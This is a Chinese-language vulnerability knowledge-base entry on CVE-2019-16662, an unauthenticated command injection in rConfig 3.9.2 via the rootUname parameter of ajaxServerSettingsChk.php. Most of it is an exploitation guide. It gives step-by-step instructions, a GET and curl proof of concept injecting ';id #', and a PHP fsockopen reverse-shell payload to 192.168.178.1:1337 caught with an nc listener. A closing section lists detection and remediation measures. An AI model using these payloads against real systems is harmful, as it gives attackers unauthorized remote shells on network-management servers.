---
id: web-php-rce-rconfig-ajaxserversettingschk-rootuname-command-injection
title: 'rConfig v3.9.2 未授权命令注入：ajaxServerSettingsChk.php 把 rootUname 拼进 sudo 命令，`;cmd #` 直接 RCE（CVE-2019-16662）'
type: scenario
domain: web
path: web/php/rce
technique: rconfig-rootuname-unauth-command-injection
tags:
- rconfig
- php
- command-injection
- rce
- unauth
- cve-2019-16662
cve:
- CVE-2019-16662
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: rConfig 3.9.2
verification:
  verified_by: V1247
  verified_at: '2026-12-14T11:51:16+08:00'
  notes: '已对照原文核对：ajaxServerSettingsChk.php 第2行取 rootUname、第12-13/21-22行 exec 拼接、;cmd # 注入与 PHP fsockopen 反弹 shell 均与源码截图、Burp 请求/响应一致；未在真实目标复现（依赖 /install 目录保留，原文为修改 exec 回显后的截图）。修正标题被 YAML 注释截断问题（加引号）。'
url: /docs/web/php/rce/web-php-rce-rconfig-ajaxserversettingschk-rootuname-command-injection/
draft: false
kb_aliases:
- CVE-2019-16662
- rConfig 未授权 RCE
- rootUname 命令注入
- ajaxServerSettingsChk.php RCE
---

## 一句话结论

rConfig v3.9.2 的 `install/lib/ajaxHandlers/ajaxServerSettingsChk.php` 把 GET 参数 `rootUname` 原样拼进 `sudo -S -u <rootUname> chmod 0777 /home 2>&1` 后交给 `exec`，未授权访问者用 `;命令 #` 闭合 sudo 参数并注释掉尾部即可执行任意命令（CVE-2019-16662）。

## 原理

- 入口在第 2 行：`$rootUname = $_GET['rootUname'];`，无任何过滤。
- 第 12 行拼接 `$rootTestCmd1 = 'sudo -S -u ' . $rootUname . ' chmod 0777 /home 2>&1';`，第 13 行 `exec($rootTestCmd1, ...)` 执行；第 21–22 行用同样方式再执行一次，因此注入的命令会被执行两次。
- 注入 `;cmd #` 后整条命令为 `sudo -S -u ;cmd # chmod 0777 /home 2>&1`：`;` 结束 sudo 命令（`sudo -u` 缺参数报错但不影响后续），`#` 注释掉原 chmod 后缀，`cmd` 由 `/bin/sh -c` 执行。
- 文件位于 `/install` 安装目录（安装向导的检查脚本），安装完成后本应删除；只要 `/install` 仍可访问（返回 200），未授权即可触发。代码中的 `safe_mode` 检查只用于生成返回数组，并不阻断后续 `exec`。
- 命令以 Web 服务用户身份执行（示例环境为 apache，uid=48）。

## 触发条件

- 目标为 rConfig v3.9.2，且 Web 根目录下保留了 `/install` 目录（`ajaxServerSettingsChk.php` 位于 `install/lib/ajaxHandlers/`）。
- PHP 未禁用 `exec`，系统有 `/bin/sh`、`sudo`。
- 目标可出网或允许反向连接（用于拿 shell）；仅验证注入可用时间/外带方式。

## 利用步骤

1. 确认安装目录存在：`GET /install` 返回 200（404 则未授权入口不可用）。
2. 注入验证：发送 `GET /install/lib/ajaxHandlers/ajaxServerSettingsChk.php?rootUname=%3Bid%20%23`（`;id #`）。原文为便于观察修改了 exec 回显，真实目标响应不回显命令输出，可用 `sleep` 测时或 DNS/HTTP 外带验证；命令会执行两次。
3. 反弹 shell（CentOS 7.7 mini 默认无 nc，用 PHP 自带 fsockopen）：`;php -r '$sock=fsockopen("IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");' #`，URL 编码后作为 `rootUname` 发送，本地 `nc -lvp PORT` 接 shell。
4. 自动化：脚本先请求 `/install` 判断 200/404，再把编码后的 payload 拼到 `rootUname` 发起请求（原文附 Python 脚本）。

## PoC

```text
# 验证命令执行（执行两次）
GET /install/lib/ajaxHandlers/ajaxServerSettingsChk.php?rootUname=%3B%69%64%20%23 HTTP/1.1
Host: target

# 等价的 curl
curl -s "http://target/install/lib/ajaxHandlers/ajaxServerSettingsChk.php" \
     --get --data-urlencode 'rootUname=;id #'
```

```text
# 反弹 shell（URL 编码后放入 rootUname）
;php -r '$sock=fsockopen("192.168.178.1",1337);exec("/bin/sh -i <&3 >&3 2>&3");' #
```

## 变体与关联

- 同版本还有登录后触发的命令注入 CVE-2019-16663（`lib/crud/search.crud.php` 的 `catCommand`），见 [[web-php-rce-rconfig-search-crud-catcommand-command-injection]]。
- 变体：任意命令均可，盲打时用 `sleep` 测时或带外通道回显；`#` 被过滤时可换用换行或其他注释组合。
- 修复提交为 rconfig/rconfig 的 6ea92aa（原文译者补充）。
- 边界：`/install` 被删除、Web 服务器拒绝访问该目录或 `exec` 被禁用时，该未授权入口不可用；利用前需按实际部署确认。

## 检测与防御

- 检测：访问 `/install/lib/ajaxHandlers/ajaxServerSettingsChk.php` 的请求记录；`rootUname` 参数出现 `;`、`|`、`&`、`` ` ``、`$` 等 shell 元字符。
- 修复：升级到包含修复提交（6ea92aa）的版本；安装完成后删除 `/install` 目录。
- 加固：禁用 `exec` 等危险函数或限制其参数来源；WAF 对参数中的元字符做拦截；Web 服务以低权限用户运行；限制服务器出网。
